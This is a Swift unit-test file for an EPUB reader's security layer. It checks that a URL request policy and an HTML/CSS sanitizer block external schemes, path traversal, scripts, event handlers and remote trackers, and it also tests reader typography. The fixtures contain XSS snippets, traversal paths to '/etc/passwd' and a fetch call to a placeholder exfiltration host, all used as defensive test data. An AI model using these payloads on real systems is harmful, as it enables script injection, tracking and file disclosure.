import Foundation
import XCTest
@testable import Liseuse

final class EPUBSecurityAndSanitizerTests: XCTestCase {

    // MARK: - 1. EPUBResourceRequestPolicy

    func testResourceRequestPolicyAllowsOnlyMatchingLocalSchemeAndBlocksExternalOrTraversal() throws {
        let token = "a1b2c3d4-e5f6-4789-abcd-0123456789ef"
        let knownChapters: Set<String> = [
            "OEBPS/text/chapter1.xhtml",
            "OEBPS/text/chapter2.xhtml"
        ]

        // Resource URL builder + evaluation
        let chapterURL = try XCTUnwrap(
            EPUBResourceRequestPolicy.makeResourceURL(
                sessionToken: token,
                archivePath: "OEBPS/text/chapter1.xhtml"
            )
        )
        XCTAssertEqual(chapterURL.scheme, "liseuse-epub")
        XCTAssertEqual(chapterURL.host, token)
        XCTAssertEqual(
            EPUBResourceRequestPolicy.evaluateRequestURL(
                chapterURL,
                expectedSessionToken: token,
                knownChapterPaths: knownChapters
            ),
            .navigateToChapter(archivePath: "OEBPS/text/chapter1.xhtml", fragment: nil)
        )

        // Chapter navigation with fragment
        let chapterWithFragment = URL(string: "liseuse-epub://\(token)/OEBPS/text/chapter2.xhtml#section-4")
        XCTAssertEqual(
            EPUBResourceRequestPolicy.evaluateRequestURL(
                chapterWithFragment,
                expectedSessionToken: token,
                knownChapterPaths: knownChapters
            ),
            .navigateToChapter(archivePath: "OEBPS/text/chapter2.xhtml", fragment: "section-4")
        )

        // Local asset (image/CSS/font)
        let imageURL = try XCTUnwrap(
            EPUBResourceRequestPolicy.makeResourceURL(
                sessionToken: token,
                archivePath: "OEBPS/images/fig 1.png"
            )
        )
        XCTAssertEqual(
            EPUBResourceRequestPolicy.evaluateRequestURL(
                imageURL,
                expectedSessionToken: token,
                knownChapterPaths: knownChapters
            ),
            .allowLocalResource(archivePath: "OEBPS/images/fig 1.png")
        )

        // Blocked URLs: nil, external schemes, wrong token, userinfo, port, path traversal, backslash, null
        let blockedURLs: [URL?] = [
            nil,
            URL(string: "http://example.com/tracker.gif"),
            URL(string: "https://cdn.example.com/style.css"),
            URL(string: "file:///etc/passwd"),
            URL(string: "ftp://files.example.com/book.epub"),
            URL(string: "javascript:alert(1)"),
            URL(string: "data:text/html,<script>alert(1)</script>"),
            URL(string: "blob:https://example.com/uuid"),
            URL(string: "mailto:reader@example.com"),
            URL(string: "tel:+33123456789"),
            URL(string: "about:blank"),
            URL(string: "liseuse-epub://different-token/OEBPS/text/chapter1.xhtml"),
            URL(string: "liseuse-epub://user:pass@\(token)/OEBPS/text/chapter1.xhtml"),
            URL(string: "liseuse-epub://user@\(token)/OEBPS/text/chapter1.xhtml"),
            URL(string: "liseuse-epub://\(token):8080/OEBPS/text/chapter1.xhtml"),
            URL(string: "liseuse-epub://\(token)/OEBPS/../secret.txt"),
            URL(string: "liseuse-epub://\(token)/OEBPS/%2e%2e/secret.txt"),
            URL(string: "liseuse-epub://\(token)/OEBPS/%5csecret.txt"),
            URL(string: "liseuse-epub://\(token)/OEBPS/file%00.xhtml"),
            URL(string: "liseuse-epub://\(token)/")
        ]

        for blockedURL in blockedURLs {
            XCTAssertEqual(
                EPUBResourceRequestPolicy.evaluateRequestURL(
                    blockedURL,
                    expectedSessionToken: token,
                    knownChapterPaths: knownChapters
                ),
                .blockExternal,
                "Expected URL to be blocked: \(blockedURL?.absoluteString ?? "nil")"
            )
        }

        // makeResourceURL rejects invalid tokens or traversal paths
        XCTAssertNil(EPUBResourceRequestPolicy.makeResourceURL(sessionToken: "", archivePath: "OEBPS/a.xhtml"))
        XCTAssertNil(EPUBResourceRequestPolicy.makeResourceURL(sessionToken: "bad/token", archivePath: "OEBPS/a.xhtml"))
        XCTAssertNil(EPUBResourceRequestPolicy.makeResourceURL(sessionToken: token, archivePath: "../etc/passwd"))
    }

    func testResourceMIMETypes() {
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/text/ch1.xhtml"), "text/html; charset=utf-8")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/text/ch1.html"), "text/html; charset=utf-8")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/styles/book.css"), "text/css; charset=utf-8")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/images/cover.jpg"), "image/jpeg")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/images/fig.png"), "image/png")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/images/anim.gif"), "image/gif")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/images/photo.webp"), "image/webp")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/images/vector.svg"), "image/svg+xml")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/fonts/serif.ttf"), "font/ttf")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/fonts/serif.otf"), "font/otf")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/fonts/serif.woff"), "font/woff")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/fonts/serif.woff2"), "font/woff2")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/data/raw.bin"), "application/octet-stream")
    }

    // MARK: - 2. HTML & CSS Offline Sanitization

    func testSanitizeChapterHTMLStripsActiveAndExternalContentWhilePreservingLocalAssets() {
        let rawXHTML = """
        <?xml version="1.0" encoding="UTF-8"?>
        <html xmlns="http://www.w3.org/1999/xhtml">
          <head>
            <title>Chapitre Test</title>
            <base href="https://evil.example/"/>
            <meta http-equiv="refresh" content="0;url=https://evil.example/redirect"/>
            <meta http-equiv="Content-Security-Policy" content="default-src *"/>
            <link rel="stylesheet" href="https://cdn.example/a.css"/>
            <link rel="stylesheet" href="book.css"/>
            <style>
              @import url("https://cdn.example/remote.css");
              body { background-image: url("http://tracker.example/bg.png"); }
              .local { background-image: url("../images/ornament.png"); }
            </style>
            <script>alert('xss-head');</script>
          </head>
          <body onload="evilInit()">
            <h1 onclick="steal()">Titre du Chapitre</h1>
            <iframe src="https://evil.example/frame"></iframe>
            <object data="https://evil.example/payload.swf"></object>
            <embed src="https://evil.example/embed.bin"/>
            <img src="https://tracker.example/p.gif" onerror="beacon()"/>
            <img src="../images/fig.png" alt="Illustration locale"/>
            <a href="javascript:alert(1)">Lien piégé</a>
            <a href="chapter2.xhtml#sec1">Chapitre suivant</a>
            <script type="text/javascript">
              fetch("https://tracker.example/exfil");
            </script>
          </body>
        </html>
        """

        let typography = EPUBTypographySettings(
            theme: .papier,
            fontFamily: .serif,
            fontSizePoints: 18.0,
            lineSpacing: .normal,
            twoColumns: false
        )

        let sanitized = EPUBContentSanitizer.sanitizeChapterHTML(
            rawXHTML,
            chapterArchivePath: "OEBPS/text/chapter1.xhtml",
            sessionToken: "session-token",
            typography: typography
        )
        let lower = sanitized.lowercased()

        // Active / dangerous elements & attributes removed
        XCTAssertFalse(lower.contains("<script"))
        XCTAssertFalse(lower.contains("xss-head"))
        XCTAssertFalse(lower.contains("<iframe"))
        XCTAssertFalse(lower.contains("<object"))
        XCTAssertFalse(lower.contains("<embed"))
        XCTAssertFalse(lower.contains("<base"))
        XCTAssertFalse(lower.contains("http-equiv=\"refresh\""))
        XCTAssertFalse(lower.contains("default-src *"))
        XCTAssertFalse(lower.contains("onload="))
        XCTAssertFalse(lower.contains("onclick="))
        XCTAssertFalse(lower.contains("onerror="))
        XCTAssertFalse(lower.contains("javascript:"))

        // External trackers / stylesheets / URLs removed
        XCTAssertFalse(lower.contains("https://tracker.example"))
        XCTAssertFalse(lower.contains("http://tracker.example"))
        XCTAssertFalse(lower.contains("https://cdn.example"))
        XCTAssertFalse(lower.contains("https://evil.example"))

        // Internal relative EPUB assets & links preserved
        XCTAssertTrue(sanitized.contains(#"href="book.css""#))
        XCTAssertTrue(sanitized.contains(#"src="../images/fig.png""#))
        XCTAssertTrue(sanitized.contains(#"url("../images/ornament.png")"#))
        XCTAssertTrue(sanitized.contains(#"href="chapter2.xhtml#sec1""#))
        XCTAssertTrue(sanitized.contains("Titre du Chapitre"))

        // Strict CSP & reader stylesheet injected
        XCTAssertTrue(sanitized.contains("default-src 'none'"))
        XCTAssertTrue(sanitized.contains("script-src 'none'"))
        XCTAssertTrue(sanitized.contains("connect-src 'none'"))
        XCTAssertTrue(sanitized.contains("img-src liseuse-epub: data:"))
        XCTAssertTrue(sanitized.contains(#"<style id="liseuse-reader-style">"#))
    }

    func testSanitizeCSSStripsExternalImportsAndURLsWhilePreservingRelativeAssets() {
        let rawCSS = """
        @import url("https://fonts.example/serif.css");
        @import 'http://cdn.example/reset.css';
        @import "//cdn.example/proto-relative.css";
        @import url("local-reset.css");
        .hero {
          background-image: url("https://tracker.example/pixel.gif");
        }
        .bad-http {
          background: url(http://tracker.example/a.png);
        }
        .local-art {
          background-image: url("../images/chapter-head.png");
        }
        """

        let cleaned = EPUBContentSanitizer.sanitizeCSS(rawCSS)
        let lower = cleaned.lowercased()

        XCTAssertFalse(lower.contains("https://fonts.example"))
        XCTAssertFalse(lower.contains("http://cdn.example"))
        XCTAssertFalse(lower.contains("//cdn.example"))
        XCTAssertFalse(lower.contains("https://tracker.example"))
        XCTAssertFalse(lower.contains("http://tracker.example"))
        XCTAssertTrue(cleaned.contains(#"@import url("local-reset.css");"#))
        XCTAssertTrue(cleaned.contains(#"url("../images/chapter-head.png")"#))
    }

    func testSanitizeChapterHTMLWrapsFragmentWithoutHeadTag() {
        let fragment = "<p>Paragraphe isolé sans balise head.</p><script>bad()</script>"
        let sanitized = EPUBContentSanitizer.sanitizeChapterHTML(
            fragment,
            chapterArchivePath: "OEBPS/ch1.xhtml",
            sessionToken: "tok",
            typography: EPUBTypographySettings()
        )

        XCTAssertTrue(sanitized.contains("<head>"))
        XCTAssertTrue(sanitized.contains("default-src 'none'"))
        XCTAssertTrue(sanitized.contains(#"<style id="liseuse-reader-style">"#))
        XCTAssertTrue(sanitized.contains("Paragraphe isolé sans balise head."))
        XCTAssertFalse(sanitized.lowercased().contains("<script"))
    }

    // MARK: - 3. Editorial Typography CSS & French Display Helpers

    func testBuildReaderCSSEmitsExactEditorialThemesFontsAndClampedSizes() {
        // French display helpers
        XCTAssertEqual(ReaderFontFamily.serif.displayName, "Serif")
        XCTAssertEqual(ReaderFontFamily.sansSerif.displayName, "Sans-serif")
        XCTAssertEqual(ReaderFontFamily.dyslexic.displayName, "Lisible")
        XCTAssertEqual(ReaderLineSpacing.compact.displayName, "Compact")
        XCTAssertEqual(ReaderLineSpacing.normal.displayName, "Normal")
        XCTAssertEqual(ReaderLineSpacing.relaxed.displayName, "Aéré")

        // Papier + Serif + Compact
        let papierCSS = EPUBContentSanitizer.buildReaderCSS(
            EPUBTypographySettings(
                theme: .papier,
                fontFamily: .serif,
                fontSizePoints: 8.0, // clamped to 13.0
                lineSpacing: .compact,
                twoColumns: false
            )
        )
        XCTAssertTrue(papierCSS.contains("#FAF8F4"))
        XCTAssertTrue(papierCSS.contains("#1C1B18"))
        XCTAssertTrue(papierCSS.contains("Iowan Old Style"))
        XCTAssertTrue(papierCSS.contains("font-size: 13.0px !important;"))
        XCTAssertTrue(papierCSS.contains("line-height: 1.28 !important;"))

        // Sépia + Sans-serif + Normal
        let sepiaCSS = EPUBContentSanitizer.buildReaderCSS(
            EPUBTypographySettings(
                theme: .sepia,
                fontFamily: .sansSerif,
                fontSizePoints: 18.0,
                lineSpacing: .normal,
                twoColumns: false
            )
        )
        XCTAssertTrue(sepiaCSS.contains("#F4ECD8"))
        XCTAssertTrue(sepiaCSS.contains("#1C1B18"))
        XCTAssertTrue(sepiaCSS.contains("-apple-system"))
        XCTAssertTrue(sepiaCSS.contains("font-size: 18.0px !important;"))
        XCTAssertTrue(sepiaCSS.contains("line-height: 1.58 !important;"))

        // Nuit + Lisible (Dyslexic) + Aéré — preserves images WITHOUT invert()
        let nuitCSS = EPUBContentSanitizer.buildReaderCSS(
            EPUBTypographySettings(
                theme: .nuit,
                fontFamily: .dyslexic,
                fontSizePoints: 99.0, // clamped to 32.0
                lineSpacing: .relaxed,
                twoColumns: true
            )
        )
        XCTAssertTrue(nuitCSS.contains("#141413"))
        XCTAssertTrue(nuitCSS.contains("#EDEAE2"))
        XCTAssertTrue(nuitCSS.contains("Atkinson Hyperlegible"))
        XCTAssertTrue(nuitCSS.contains("letter-spacing: 0.03em;"))
        XCTAssertTrue(nuitCSS.contains("word-spacing: 0.08em;"))
        XCTAssertTrue(nuitCSS.contains("font-size: 32.0px !important;"))
        XCTAssertTrue(nuitCSS.contains("line-height: 1.90 !important;"))
        XCTAssertTrue(nuitCSS.contains("opacity: 0.92;"))
        XCTAssertFalse(nuitCSS.lowercased().contains("invert"))
    }
}
